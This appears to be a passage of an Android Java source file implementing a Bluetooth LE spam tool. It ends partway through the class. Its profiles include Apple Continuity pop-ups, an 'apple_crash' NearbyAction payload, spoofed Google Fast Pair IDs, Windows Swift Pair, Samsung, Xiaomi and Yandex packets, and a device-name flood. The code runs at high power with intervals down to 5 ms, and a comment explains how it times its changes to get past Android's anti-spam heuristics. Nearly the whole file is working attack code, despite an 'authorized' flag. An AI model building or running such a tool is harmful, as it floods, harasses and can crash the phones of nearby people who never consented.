/* SPDX-License-Identifier: GPL-3.0-or-later
 * Copyright 2026 Lambda Project.
 */
package org.lambdaproject.lambda;

import android.bluetooth.BluetoothAdapter;
import android.bluetooth.BluetoothManager;
import android.bluetooth.le.AdvertiseCallback;
import android.bluetooth.le.AdvertiseData;
import android.bluetooth.le.AdvertiseSettings;
import android.bluetooth.le.AdvertisingSet;
import android.bluetooth.le.AdvertisingSetCallback;
import android.bluetooth.le.AdvertisingSetParameters;
import android.bluetooth.le.BluetoothLeAdvertiser;
import android.content.Context;
import android.os.ParcelUuid;
import android.os.SystemClock;
import org.json.JSONArray;
import org.json.JSONObject;

import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collections;
import java.util.HashSet;
import java.util.Set;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Random;
import java.util.concurrent.CancellationException;
import java.util.concurrent.ConcurrentLinkedQueue;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicInteger;

/** Bounded BLE advertising job for the authorized lab. Runs on the app
 *  process Bluetooth LE advertiser (legacy startAdvertising, one payload at
 *  a time), never through the root worker.
 *
 *  Protocol reference: the GPL-3.0 blespam project (github.com/tutozz/blespam).
 *  Only its documented on-air protocol facts, extracted in SPEC.md, were used;
 *  this is an original Java implementation with a small curated subset of the
 *  model/ID tables. */
final class BleSpamJob {
    static final String[] PROFILES={"apple_device","apple_action","apple_crash","apple_notyours",
        "windows_swift","windows_swift_headphones","android_fastpair","samsung_buds","samsung_watch",
        "xiaomi","yandex","vzhuh","name_flood","custom"};
    static final int DEFAULT_DURATION=120,DEFAULT_INTERVAL=250,MIN_INTERVAL=5,MAX_DURATION=1800,MAX_INTERVAL=2000;
    private static final int MAX_AD=31;
    // Flags(3)+name(2+n)+incomplete UUID list(4)+TX power(3) = 12+n, so 19
    // bytes is the largest name that keeps the reference packet at 31.
    private static final int MAX_FLOOD_NAME=MAX_AD-12,DEFAULT_FLOOD_SETS=8,MAX_FLOOD_SETS=8;
    private static final int APPLE_TICK_MS=200,MAX_CONSECUTIVE_ERRORS=10,EVENT_RING=12;
    private static final AdvertiseSettings SETTINGS=new AdvertiseSettings.Builder()
        .setAdvertiseMode(AdvertiseSettings.ADVERTISE_MODE_LOW_LATENCY)
        .setTxPowerLevel(AdvertiseSettings.ADVERTISE_TX_POWER_HIGH)
        .setConnectable(false)
        .setTimeout(0)
        .build();
    // NameFlood: each set needs its own controller-assigned address, but phone UIs
    // only list connectable/scannable devices, so prefer that and fall back stepwise.
    private static AdvertisingSetParameters floodParameters(){
        for(boolean scannable:new boolean[]{true,false}){
            try{return new AdvertisingSetParameters.Builder().setLegacyMode(false).setAnonymous(false)
                .setConnectable(true).setScannable(scannable)
                .setInterval(AdvertisingSetParameters.INTERVAL_MIN).setTxPowerLevel(AdvertisingSetParameters.TX_POWER_HIGH).build();}catch(RuntimeException ignored){}
        }
        try{return new AdvertisingSetParameters.Builder().setLegacyMode(true).setConnectable(true).setScannable(true)
            .setInterval(AdvertisingSetParameters.INTERVAL_MIN).setTxPowerLevel(AdvertisingSetParameters.TX_POWER_HIGH).build();}catch(RuntimeException ignored){}
        return new AdvertisingSetParameters.Builder().setLegacyMode(false).setAnonymous(false)
            .setConnectable(false).setScannable(false)
            .setInterval(AdvertisingSetParameters.INTERVAL_MIN).setTxPowerLevel(AdvertisingSetParameters.TX_POWER_HIGH).build();
    }
    private static final AdvertisingSetParameters FLOOD_PARAMETERS=floodParameters();
    private static final ParcelUuid FAST_PAIR_UUID=ParcelUuid.fromString("0000fe2c-0000-1000-8000-00805f9b34fb");
    private static final ParcelUuid VZHUH_UUID=ParcelUuid.fromString("00001840-0000-1000-8000-00805f9b34fb");
    private static final ParcelUuid HID_UUID=ParcelUuid.fromString("00001812-0000-1000-8000-00805f9b34fb");
    // Original short names for name_mode=random; each is 1-20 printable ASCII chars.
    private static final String[] NAME_POOL={
        "Pixel Buds Pro","Galaxy Watch6","Surface Buds","ThinkPad Mouse","JBL Flip 6","Bose QC45",
        "Sony XM5","Anker Soundcore","Mi Smart Band","Echo Buds","Fire TV Remote","Roomba 980",
        "GoPro Hero 12","Steam Deck","Nintendo Switch","Garmin Watch","Withings Scale","Dell KB522",
        "Logitech MX","Huawei FreeBuds","OnePlus Buds","Nothing Ear (2)","Tesla Model 3","Kindle Paperwhite"};
    private static final byte[] VZHUH={(byte)0x4C,0x51,0x76,0x48,0x55,0x76,0x76,0x52,0x4C,0x54,0x67,0x34};
    // Curated subsets: AirPods/Beats/AirTag, common Fast Pair buds/watches/phones, station codes.
    private static final int[] APPLE_MODELS={0x0E20,0x1420,0x2420,0x0F20,0x1320,0x0A20,0x0220,0x0B20,0x1220,0x1120,0x0920,0x0055,0x0030};
    private static final int[] APPLE_ACTIONS={0x13,0x27,0x20,0x1E,0x09,0x0B,0x01,0x06,0x05,0x21};
    private static final int[] FAST_PAIR_IDS={0x0582FD,0x92BBBD,0xCD8256,0xD446A7,0x0577B1,0xA7C128,0x000006,0x000007,0x00000A,0x000047};
    // Curated real Google Fast Pair debug/registered model IDs (name -> 6-hex id)
    // offered by the UI selector; random android_fastpair keeps FAST_PAIR_IDS.
    static final LinkedHashMap<String,String> FAST_PAIR_MODELS=new LinkedHashMap<>();
    static{
        String[][] models={{"Rickroll","DCE9EA"},{"Obama","7C6CDB"},{"FBI","E2106F"},{"Free Robux","77FF67"},
            {"Free VBucks","AA187F"},{"Boykisser","F38C02"},{"Tesla","B37A62"},{"Ryanair","005EF9"},
            {"Foocorp Foophones","000008"},{"Arduino 101","000047"},{"Bisto CSR8670 Dev Board","0001F0"},
            {"Anti-Spoof Test","00000A"},{"Talking Sasquach","13B39D"},{"ClownMaster","AA1FE1"},
            {"Flipper Zero","D99CA1"}};
        for(String[] m:models)FAST_PAIR_MODELS.put(m[0],m[1]);
    }
    // Random Fast Pair mixes the real product IDs with the debug/joke models.
    private static final int[] FAST_PAIR_RANDOM_IDS=buildFastPairRandom();
    private static int[] buildFastPairRandom(){
        int[] base=FAST_PAIR_IDS;int[] all=new int[base.length+FAST_PAIR_MODELS.size()];int i=0;
        for(int id:base)all[i++]=id;
        for(String hex:FAST_PAIR_MODELS.values())all[i++]=Integer.parseInt(hex,16);
        return all;
    }
    private static final int[] BUDS_IDS={0xEE7A0C,0x9D1700};
    private static final int[] WATCH_IDS={0x1A,0x0A,0x01,0x0C,0x11,0x20,0x30,0x40,0x60};
    private static final int[][] YANDEX_CODES={{0x1D,0x3B},{0x1D,0x4B},{0x09,0x4B},{0x07,0x4B},{0x05,0x4B},{0x02,0x4B}};

    private final CoreEngine.Job job;
    private final Context c;
    private final Random random=new Random();
    private final JSONArray events=new JSONArray();
    private BluetoothLeAdvertiser advertiser;
    private BluetoothAdapter adapter;
    private AdvertiseCallback active;
    private final Set<AdvertiseCallback> startedCallbacks=Collections.synchronizedSet(new HashSet<>());
    private JSONArray profilesJson;
    private long started;
    private int sent,consecutiveErrors;
    private final AtomicInteger errors=new AtomicInteger();
    private boolean burst,randomNames;
    private String deviceName;
    private int floodSets=DEFAULT_FLOOD_SETS,floodCursor,setsStarted;
    private boolean floodAttempted,floodStarted;
    private Ad floodAd;
    private String adapterBefore;
    private final List<SetCallback> setCallbacks=new ArrayList<>();
    private final AtomicInteger activeSets=new AtomicInteger(),pendingSets=new AtomicInteger();
    private final ConcurrentLinkedQueue<Integer> setResults=new ConcurrentLinkedQueue<>();
    private final ConcurrentLinkedQueue<Integer> burstResults=new ConcurrentLinkedQueue<>();

    BleSpamJob(CoreEngine core,CoreEngine.Job job){this.job=job;this.c=core.context;}

    static void validate(JSONObject a)throws Exception {
        CoreEngine.keys(a,"profiles","duration_seconds","interval_ms","device_name","name_mode","flood_sets","burst","custom_company","custom_hex","fastpair_model","authorized");
        JSONArray list=a.optJSONArray("profiles");
        if(list==null||list.length()<1||list.length()>8)throw new IllegalArgumentException("invalid_profiles");
        boolean custom=false,flood=false,fastPair=false;
        for(int i=0;i<list.length();i++){
            Object v=list.opt(i);
            if(!(v instanceof String)||!Arrays.asList(PROFILES).contains(v))throw new IllegalArgumentException("invalid_profiles");
            if(v.equals("custom"))custom=true;
            if(v.equals("name_flood"))flood=true;
            if(v.equals("android_fastpair"))fastPair=true;
        }
        if(a.has("duration_seconds")){
            Object v=a.opt("duration_seconds");
            if(!(v instanceof Integer)||(Integer)v<10||(Integer)v>MAX_DURATION)throw new IllegalArgumentException("invalid_duration_seconds");
        }
        if(a.has("interval_ms")){
            Object v=a.opt("interval_ms");
            if(!(v instanceof Integer)||(Integer)v<MIN_INTERVAL||(Integer)v>MAX_INTERVAL)throw new IllegalArgumentException("invalid_interval_ms");
        }
        if(a.has("device_name")){
            Object v=a.opt("device_name");
            if(!(v instanceof String)||!((String)v).matches("[\\x20-\\x7e]{1,20}"))throw new IllegalArgumentException("invalid_device_name");
        }
        if(a.has("name_mode")){
            Object v=a.opt("name_mode");
            if(!(v instanceof String)||!(((String)v).equals("fixed")||((String)v).equals("random")))throw new IllegalArgumentException("invalid_name_mode");
        }
        if(a.has("flood_sets")){
            Object v=a.opt("flood_sets");
            if(!(v instanceof Integer)||(Integer)v<1||(Integer)v>MAX_FLOOD_SETS||!flood)throw new IllegalArgumentException("invalid_flood_sets");
        }
        if(a.has("burst")&&!(a.opt("burst") instanceof Boolean))throw new IllegalArgumentException("invalid_burst");
        if(a.has("fastpair_model")){
            Object v=a.opt("fastpair_model");
            if(!fastPair||!(v instanceof String)||!((String)v).matches("[0-9A-Fa-f]{6}"))throw new IllegalArgumentException("invalid_fastpair_model");
        }
        if(custom){
            Object company=a.opt("custom_company");
            if(!(company instanceof Integer)||(Integer)company<0||(Integer)company>65535)throw new IllegalArgumentException("invalid_custom_company");
            Object hex=a.opt("custom_hex");
            if(!(hex instanceof String)||!((String)hex).matches("[0-9a-fA-F]{0,54}")||((String)hex).length()%2!=0)throw new IllegalArgumentException("invalid_custom_hex");
        }else if(a.has("custom_company")||a.has("custom_hex"))throw new IllegalArgumentException("invalid_custom_company");
        if(!(a.opt("authorized") instanceof Boolean)||!a.optBoolean("authorized"))throw new IllegalArgumentException("invalid_authorized");
    }

    JSONObject run()throws Exception {
        started=SystemClock.elapsedRealtime();
        BluetoothManager manager=c.getSystemService(BluetoothManager.class);
        adapter=manager==null?null:manager.getAdapter();
        if(adapter==null)throw new IllegalStateException("adapter_unavailable");
        if(!adapter.isEnabled())throw new IllegalStateException("bluetooth_off");
        BluetoothLeAdvertiser le=adapter.getBluetoothLeAdvertiser();
        if(le==null)throw new IllegalStateException("advertiser_unavailable");
        advertiser=le;
        JSONObject args=job.args();
        JSONArray list=args.getJSONArray("profiles");
        String[] profiles=new String[list.length()];
        for(int i=0;i<profiles.length;i++)profiles[i]=list.getString(i);
        profilesJson=new JSONArray(list.toString());
        int duration=args.optInt("duration_seconds",DEFAULT_DURATION);
        int interval=args.optInt("interval_ms",DEFAULT_INTERVAL);
        deviceName=args.optString("device_name","LambdaOS");
        randomNames=args.optString("name_mode","fixed").equals("random");
        burst=args.optBoolean("burst",false);
        floodSets=Math.max(1,Math.min(MAX_FLOOD_SETS,args.optInt("flood_sets",DEFAULT_FLOOD_SETS)));
        int fastPairModel=-1,fastPairRandom=-1;long fastPairUntil=0;
        String fastPairHex=args.optString("fastpair_model","");
        if(!fastPairHex.isEmpty())fastPairModel=Integer.parseInt(fastPairHex,16);
        int company=args.optInt("custom_company",0);
        byte[] customPayload=parseHex(args.optString("custom_hex",""));
        long deadline=started+duration*1000L;
        String outcome="completed",error=null;
        try{
            event("start "+profiles.length+" profile(s), "+duration+" s");
            String previous=null;
            int rotation=0,modelCursor=0,actionCursor=0;
            while(SystemClock.elapsedRealtime()<deadline){
                job.check();
                drainSetResults();
                String profile=profiles[rotation++%profiles.length];
                if(!profile.equals(previous)){event("profile "+profile);previous=profile;}
                long tick=profile.startsWith("apple_")?APPLE_TICK_MS:interval;
                if(profile.equals("name_flood")){
                    if(!floodAttempted){
                        floodAttempted=true;
                        startFloodSets();
                        publish(profile,interval);
                        if(floodStarted){job.pause(tick);continue;}
                    }
                    if(floodStarted){
                        if(restartFloodSet())sent++;
                        publish(profile,interval);
                        job.pause(tick);
                        continue;
                    }
                    publish(profile,interval);
                    account(advertise(floodAd,tick),floodAd.label);
                    publish(profile,interval);
                    continue;
                }
                Ad ad;
                switch(profile){
                    case "apple_device":ad=appleProximity(APPLE_MODELS[modelCursor++%APPLE_MODELS.length],0x07);break;
                    case "apple_notyours":ad=appleProximity(APPLE_MODELS[modelCursor++%APPLE_MODELS.length],0x01);break;
                    case "apple_action":ad=nearbyAction(APPLE_ACTIONS[actionCursor++%APPLE_ACTIONS.length],false);break;
                    case "apple_crash":ad=nearbyAction(APPLE_ACTIONS[actionCursor++%APPLE_ACTIONS.length],true);break;
                    case "windows_swift":ad=swiftPair(swiftName(),false);break;
                    case "windows_swift_headphones":ad=swiftPair(swiftName(),true);break;
                    case "android_fastpair":
                        if(fastPairModel>=0)ad=fastPair(fastPairModel);
                        else{
                            // Hold one model ~2 s: flipping IDs every tick trips Android's anti-spam heuristics.
                            long nowMs=SystemClock.elapsedRealtime();
                            if(fastPairRandom<0||nowMs>=fastPairUntil){fastPairRandom=FAST_PAIR_RANDOM_IDS[random.nextInt(FAST_PAIR_RANDOM_IDS.length)];fastPairUntil=nowMs+2000;}
                            ad=fastPair(fastPairRandom);
                        }
                        break;
                    case "samsung_buds":ad=samsungBuds(BUDS_IDS[random.nextInt(BUDS_IDS.length)]);break;
                    case "samsung_watch":ad=samsungWatch(WATCH_IDS[random.nextInt(WATCH_IDS.length)]);break;
                    case "xiaomi":ad=xiaomi();break;
                    case "yandex":ad=yandex(YANDEX_CODES[random.nextInt(YANDEX_CODES.length)]);break;
                    case "vzhuh":ad=vzhuh();break;
                    default:ad=custom(company,customPayload);break;
                }
                publish(profile,interval);
                account(advertise(ad,tick),ad.label);
                publish(profile,interval);
            }
            outcome=job.cancelled?"stopped":"completed";
        }catch(SecurityException e){
            throw e;
        }catch(CancellationException e){
            outcome="stopped";
        }catch(Exception e){
            outcome="failed";
            error=e.getMessage()==null?e.getClass().getSimpleName():e.getMessage();
            event("failed "+error);
        }finally{
            stopFloodSets();
            restoreAdapterName();
            stopActive();
            drainSetResultsQuietly();
            drainBurstResultsQuietly();
        }
        JSONObject result=new JSONObject().put("outcome",outcome).put("sent",sent)
            .put("seconds",(SystemClock.elapsedRealtime()-started)/1000)
            .put("profiles",new JSONArray(profilesJson.toString())).put("errors",errors.get())
            .put("events",new JSONArray(events.toString())).put("restored",true)
            .put("sets",setsStarted).put("burst",burst);
        if(error!=null)result.put("error",error);
        return result;
    }

    private void account(int status,String label)throws Exception {
        if(status==AdvertiseCallback.ADVERTISE_FAILED_TOO_MANY_ADVERTISERS){
            // 5 ms restarts can overlap the asynchronous stop; the controller
            // reports saturation. Count it, back off, but do not abort the run.
            errors.incrementAndGet();consecutiveErrors=0;event("error "+failureName(status)+" "+label);
            job.pause(250);return;
        }
        if(status<=0){
            // <=0: success, or no callback before the tick ended.
            sent++;
            if(!burst)consecutiveErrors=0;
            return;
        }
        errors.incrementAndGet();consecutiveErrors++;
        event("error "+failureName(status)+" "+label);
        if(consecutiveErrors>MAX_CONSECUTIVE_ERRORS)throw new IllegalStateException("advertiser_unavailable");
        job.pause(Math.min(2000,150L*consecutiveErrors));
    }

    private String swiftName(){return randomNames?NAME_POOL[random.nextInt(NAME_POOL.length)]:deviceName;}

    private int advertise(Ad ad,long tick)throws Exception {
        if(burst){
            // No callback wait: the stack's callback floor (~200 ms) is longer
            // than short intervals, so count the start optimistically and poll
            // failures through a queue on the job thread.
            AdvertiseCallback callback=new AdvertiseCallback(){
                @Override public void onStartSuccess(AdvertiseSettings settings){burstResults.add(0);}
                @Override public void onStartFailure(int errorCode){burstResults.add(errorCode);}
            };
            try{
                advertiser.startAdvertising(SETTINGS,ad.data,ad.scan,callback);
            }catch(SecurityException e){
                throw e;
            }catch(RuntimeException e){
                return AdvertiseCallback.ADVERTISE_FAILED_INTERNAL_ERROR;
            }
            startedCallbacks.add(callback);
            active=callback;
            job.pause(tick);
            stop(callback);
            settleAfterStop(tick);
            drainBurstResults(ad.label);
            return 0;
        }
        final CountDownLatch done=new CountDownLatch(1);
        final AtomicInteger status=new AtomicInteger(-1);
        AdvertiseCallback callback=new AdvertiseCallback(){
            @Override public void onStartSuccess(AdvertiseSettings settings){status.set(0);done.countDown();}
            @Override public void onStartFailure(int errorCode){status.set(errorCode);done.countDown();}
        };
        try{
            advertiser.startAdvertising(SETTINGS,ad.data,ad.scan,callback);
        }catch(SecurityException e){
            throw e;
        }catch(RuntimeException e){
            return AdvertiseCallback.ADVERTISE_FAILED_INTERNAL_ERROR;
        }
        startedCallbacks.add(callback);
        active=callback;
        long until=SystemClock.elapsedRealtime()+tick;
        done.await(Math.min(tick,500),TimeUnit.MILLISECONDS);
        long left=until-SystemClock.elapsedRealtime();
        if(left>0)job.pause(left);
        stop(callback);
        settleAfterStop(tick);
        return status.get();
    }

    private void drainBurstResults(String label)throws Exception {
        Integer result;
        while((result=burstResults.poll())!=null){
            if(result==0){consecutiveErrors=0;continue;}
            if(result==AdvertiseCallback.ADVERTISE_FAILED_TOO_MANY_ADVERTISERS){errors.incrementAndGet();consecutiveErrors=0;event("error "+failureName(result)+" "+label);job.pause(100);continue;}
            errors.incrementAndGet();consecutiveErrors++;
            event("error "+failureName(result)+" "+label);
            if(consecutiveErrors>MAX_CONSECUTIVE_ERRORS)throw new IllegalStateException("advertiser_unavailable");
        }
    }

    /** NameFlood over extended sets. Android has no raw-AD API: the local name
     *  comes from the adapter name (set now, restored in run's finally), the
     *  HID UUID from addServiceUuid (complete-list type 0x03, not 0x02) and the
     *  TX-power AD from the controller's actual level. Extended advertising
     *  drops the Flags AD, so the real packet is 9+name bytes; the 19-byte
     *  name cap also keeps the reference packet with Flags at 31. */
    private void startFloodSets()throws Exception {
        String name=randomNames?NAME_POOL[random.nextInt(NAME_POOL.length)]:deviceName;
        if(name.length()>MAX_FLOOD_NAME)name=name.substring(0,MAX_FLOOD_NAME);
        renameAdapter(name);
        floodAd=new Ad("name flood "+name,new AdvertiseData.Builder().addServiceUuid(HID_UUID)
            .setIncludeDeviceName(true).setIncludeTxPowerLevel(true).build());
        event("name flood "+name);
        if(!extendedSupported()){event("extended advertising unavailable");return;}
        for(int i=0;i<floodSets;i++){
            if(!startSet())break;
            setsStarted++;
        }
        floodStarted=setsStarted>0;
        event("name flood "+setsStarted+" set(s)");
    }

    private boolean startSet()throws Exception {
        job.check();
        SetCallback callback=new SetCallback(true);
        setCallbacks.add(callback);
        pendingSets.incrementAndGet();
        try{
            advertiser.startAdvertisingSet(FLOOD_PARAMETERS,floodAd.data,null,null,null,callback);
        }catch(SecurityException e){
            pendingSets.decrementAndGet();setCallbacks.remove(callback);throw e;
        }catch(RuntimeException e){
            pendingSets.decrementAndGet();setCallbacks.remove(callback);
            setResults.add(AdvertiseCallback.ADVERTISE_FAILED_INTERNAL_ERROR);
            return false;
        }
        long until=SystemClock.elapsedRealtime()+800;
        while(callback.status.get()<0&&SystemClock.elapsedRealtime()<until){
            job.check();
            callback.done.await(50,TimeUnit.MILLISECONDS);
        }
        if(callback.status.get()<0){
            try{advertiser.stopAdvertisingSet(callback);}catch(Exception ignored){}
            setResults.add(AdvertiseCallback.ADVERTISE_FAILED_INTERNAL_ERROR);
            return false;
        }
        return callback.status.get()==AdvertisingSetCallback.ADVERTISE_SUCCESS;
    }

    /** Stop one set and start a fresh one at its slot; a new callback keeps the
     *  old stop from decrementing the replacement's active count. */
    private boolean restartFloodSet()throws Exception {
        if(setCallbacks.isEmpty()){floodStarted=false;return false;}
        int index=floodCursor++%setCallbacks.size();
        AdvertisingSetCallback old=setCallbacks.get(index);
        if(old!=null)try{advertiser.stopAdvertisingSet(old);}catch(Exception ignored){}
        SetCallback callback=new SetCallback(false);
        setCallbacks.set(index,callback);
        pendingSets.incrementAndGet();
        try{
            advertiser.startAdvertisingSet(FLOOD_PARAMETERS,floodAd.data,null,null,null,callback);
            return true;
        }catch(SecurityException e){
            pendingSets.decrementAndGet();throw e;
        }catch(RuntimeException e){
            pendingSets.decrementAndGet();
            setResults.add(AdvertiseCallback.ADVERTISE_FAILED_INTERNAL_ERROR);
            return false;
        }
    }

    private void drainSetResults()throws Exception {
        Integer result;
        while((result=setResults.poll())!=null){
            if(result==0){consecutiveErrors=0;continue;}
            if(result==AdvertiseCallback.ADVERTISE_FAILED_TOO_MANY_ADVERTISERS){errors.incrementAndGet();consecutiveErrors=0;event("error "+failureName(result)+" set");continue;}
            errors.incrementAndGet();consecutiveErrors++;
            event("error "+failureName(result)+" set");
            if(consecutiveErrors>MAX_CONSECUTIVE_ERRORS)throw new IllegalStateException("advertiser_unavailable");
        }
        if(floodStarted&&activeSets.get()==0&&pendingSets.get()==0){
            floodStarted=false;
            event("name flood fallback legacy");
        }
    }
    private void drainSetResultsQuietly(){
        try{drainSetResults();}catch(Exception ignored){}
    }
    private void drainBurstResultsQuietly(){
        try{drainBurstResults("burst");}catch(Exception ignored){}
    }

    private void stopFloodSets(){
        if(advertiser!=null)for(AdvertisingSetCallback callback:setCallbacks)
            try{advertiser.stopAdvertisingSet(callback);}catch(Exception ignored){}
        setCallbacks.clear();
        floodStarted=false;
    }

    private boolean extendedSupported(){
        try{return adapter.isLeExtendedAdvertisingSupported();}catch(Exception e){return false;}
    }

    /** The public advertiser has no per-advertiser name; includeDeviceName reads
     *  the adapter name. Best effort: a denied rename just leaves the current
     *  name and the flood still runs. */
    private void renameAdapter(String name){
        try{
            String current=adapter.getName();
            if(name.equals(current))return;
            adapterBefore=current;
            if(!adapter.setName(name)){adapterBefore=null;event("adapter rename rejected");return;}
            try{
                long until=SystemClock.elapsedRealtime()+600;
                while(SystemClock.elapsedRealtime()<until&&!name.equals(adapter.getName())){
                    job.check();
                    Thread.sleep(20);
                }
                if(!name.equals(adapter.getName()))event("adapter rename pending");
            }catch(CancellationException e){
                throw e;
            }catch(Exception e){
                event("adapter rename pending");
            }
        }catch(SecurityException e){
            event("adapter rename denied");
        }catch(CancellationException e){
            throw e;
        }catch(Exception e){
            event("adapter rename failed");
        }
    }
    private void restoreAdapterName(){
        String before=adapterBefore;
        adapterBefore=null;
        if(before==null||adapter==null)return;
        try{if(!adapter.setName(before))event("adapter name restore rejected");}
        catch(Exception e){event("adapter name restore failed");}
    }

    private final class SetCallback extends AdvertisingSetCallback{
        final CountDownLatch done;
        final AtomicInteger status=new AtomicInteger(-1);
        volatile boolean active;
        SetCallback(boolean wait){done=wait?new CountDownLatch(1):null;}
        @Override public void onAdvertisingSetStarted(AdvertisingSet set,int txPower,int result){
            if(result==ADVERTISE_SUCCESS){
                if(!active){active=true;activeSets.incrementAndGet();}
            }
            if(pendingSets.decrementAndGet()<0)pendingSets.set(0);
            status.set(result);
            setResults.add(result);
            if(done!=null)done.countDown();
        }
        @Override public void onAdvertisingSetStopped(AdvertisingSet set){
            if(active){active=false;if(activeSets.decrementAndGet()<0)activeSets.set(0);}
        }
    }

    private void stop(AdvertiseCallback callback){
        if(active==callback)active=null;
        startedCallbacks.remove(callback);
        try{advertiser.stopAdvertising(callback);}catch(Exception ignored){}
    }
    /** At sub-20 ms ticks the controller needs a moment to process the stop before
     *  the next start; without it the stack reports TOO_MANY_ADVERTISERS. */
    private void settleAfterStop(long tick)throws Exception{
        if(tick<20)job.pause(20-tick);
    }
    private void stopActive(){
        active=null;
        AdvertiseCallback[] all;
        synchronized(startedCallbacks){all=startedCallbacks.toArray(new AdvertiseCallback[0]);}
        for(AdvertiseCallback callback:all)try{advertiser.stopAdvertising(callback);}catch(Exception ignored){}
        startedCallbacks.clear();
    }

    private void publish(String profile,int interval){
        try{
            job.progress=new JSONObject().put("phase","spam").put("seconds",(SystemClock.elapsedRealtime()-started)/1000)
                .put("sent",sent).put("profile",profile).put("profiles",new JSONArray(profilesJson.toString()))
                .put("interval_ms",interval).put("errors",errors.get()).put("sets",floodStarted?activeSets.get():0)
                .put("burst",burst).put("events",new JSONArray(events.toString()));
        }catch(Exception ignored){}
    }
    private void event(String text){
        try{
            events.put(new JSONObject().put("t",System.currentTimeMillis()).put("text",text));
            while(events.length()>EVENT_RING)events.remove(0);
        }catch(Exception ignored){}
    }

    // Apple Continuity: company 0x004C, ProximityPair 07/19, NearbyAction 0F/05.
    private Ad appleProximity(int model,int requestedPrefix){
        int prefix=model==0x0055||model==0x0030?0x05:requestedPrefix;
        byte[] p=new byte[27];
        p[0]=0x07;p[1]=0x19;p[2]=(byte)prefix;
        p[3]=(byte)(model>>8);p[4]=(byte)model;
        p[5]=0x55;
        p[6]=(byte)((random.nextInt(10)<<4)|random.nextInt(10));
        p[7]=(byte)((random.nextInt(8)<<4)|random.nextInt(10));
        p[8]=(byte)random.nextInt(256);
        p[9]=prefix==0x01?colour(model):0;
        p[10]=0x00;
        for(int i=11;i<27;i++)p[i]=(byte)random.nextInt(256);
        return manufacturer(0x004C,p,"apple continuity "+hex(model,4));
    }
    private Ad nearbyAction(int action,boolean crash){
        int flag=0xC0;
        if(action==0x21)flag=0x40;
        else if(action==0x20&&random.nextBoolean())flag=0xBF;
        else if(action==0x09&&random.nextBoolean())flag=0x40;
        byte[] p=new byte[crash?13:7];
        p[0]=0x0F;p[1]=0x05;p[2]=(byte)flag;p[3]=(byte)action;
        for(int i=4;i<7;i++)p[i]=(byte)random.nextInt(256);
        if(crash){p[7]=0x00;p[8]=0x00;p[9]=0x10;for(int i=10;i<13;i++)p[i]=(byte)random.nextInt(256);}
        return manufacturer(0x004C,p,"apple action "+hex(action,2));
    }
    private byte colour(int model){
        switch(model){
            case 0x0A20:return pick(0x00,0x02,0x03,0x0F,0x11);
            case 0x0B20:return pick(0x00,0x02,0x03,0x04,0x05,0x06,0x0B,0x0D);
            case 0x1120:return pick(0x00,0x01,0x02,0x03,0x04,0x06);
            case 0x0920:return pick(0x00,0x01,0x02,0x03,0x18,0x19);
            case 0x1220:return (byte)random.nextInt(10);
            default:return 0;
        }
    }
    private byte pick(int... values){return (byte)values[random.nextInt(values.length)];}

    // Windows Swift Pair: company 0x0006, name bytes are the tail of the payload.
    private Ad swiftPair(String name,boolean headphones){
        byte[] prefix=headphones
            ?new byte[]{0x03,0x01,(byte)0x80,(byte)0xD7,0x2F,(byte)0xD2,(byte)0xF4,0x61,(byte)0xE4,0x04,0x04,0x00}
            :new byte[]{0x03,0x00,(byte)0x80};
        byte[] raw=name.getBytes(StandardCharsets.US_ASCII);
        int length=Math.min(raw.length,MAX_AD-4-prefix.length);
        byte[] p=new byte[prefix.length+length];
        System.arraycopy(prefix,0,p,0,prefix.length);
        System.arraycopy(raw,0,p,prefix.length,length);
        return manufacturer(0x0006,p,headphones?"swift pair headphones":"swift pair");
    }

    // Android Fast Pair: service data under UUID 0xFE2C, 3-byte big-endian model ID.
    private Ad fastPair(int id){
        AdvertiseData data=new AdvertiseData.Builder().addServiceData(FAST_PAIR_UUID,be3(id))
            .addServiceUuid(FAST_PAIR_UUID).setIncludeTxPowerLevel(true).build();
        return new Ad("fast pair "+hex(id,6),data);
    }
    // Samsung EasySetup: company 0x0075. Buds split the model around 0x01; watch appends one byte.
    private Ad samsungBuds(int id){
        byte[] p=new byte[24];
        byte[] prefix={0x42,0x09,(byte)0x81,0x02,0x14,0x15,0x03,0x21,0x01,0x09};
        System.arraycopy(prefix,0,p,0,10);
        p[10]=(byte)(id>>16);p[11]=(byte)(id>>8);p[12]=0x01;p[13]=(byte)id;
        byte[] tail={0x06,0x3C,(byte)0x94,(byte)0x8E,0,0,0,0,(byte)0xC7,0};
        System.arraycopy(tail,0,p,14,10);
        // Samsung buds only pop up when the 14-byte manufacturer scan response is present too.
        AdvertiseData scan=new AdvertiseData.Builder().addManufacturerData(0x0075,new byte[14]).build();
        return new Ad("samsung buds "+hex(id,6),new AdvertiseData.Builder().addManufacturerData(0x0075,p).build(),scan);
    }
    private Ad samsungWatch(int id){
        byte[] p={0x01,0x00,0x02,0x00,0x01,0x01,(byte)0xFF,0x00,0x00,0x43,(byte)id};
        return manufacturer(0x0075,p,"samsung watch "+hex(id,2));
    }
    // Xiaomi Quick Connect: company 0x038F, random 42/4E and 0x0320..0x0350.
    private Ad xiaomi(){
        byte[] p=new byte[24];
        byte[] prefix={0x16,0x01,0x20,(byte)0xA1};
        System.arraycopy(prefix,0,p,0,4);
        p[4]=(byte)(random.nextBoolean()?0x42:0x4E);
        byte[] middle={0x17,0x0A,0x00,0x00,0x00,0x00,(byte)0x88,0x50,0x11,(byte)0xB1,(byte)0xFF};
        System.arraycopy(middle,0,p,5,11);
        int value=0x0320+random.nextInt(0x31);
        p[16]=(byte)(value>>8);p[17]=(byte)value;
        return manufacturer(0x038F,p,"xiaomi quick connect");
    }
    // Yandex: company 0x0905, two-byte station code in on-air order.
    private Ad yandex(int[] code){
        return manufacturer(0x0905,new byte[]{(byte)code[0],(byte)code[1]},"yandex station");
    }
    // Vzhuh: company 0x0000, constant 12 bytes, service UUID 0x1840 and TX power.
    private Ad vzhuh(){
        AdvertiseData data=new AdvertiseData.Builder().addManufacturerData(0x0000,VZHUH)
            .addServiceUuid(VZHUH_UUID).setIncludeTxPowerLevel(true).build();
        return new Ad("vzhuh",data);
    }
    private Ad custom(int company,byte[] payload){
        return manufacturer(company,payload,"custom");
    }

    private Ad manufacturer(int company,byte[] payload,String label){
        if(4+payload.length>MAX_AD)throw new IllegalArgumentException("payload_too_large");
        return new Ad(label,new AdvertiseData.Builder().addManufacturerData(company,payload).build());
    }
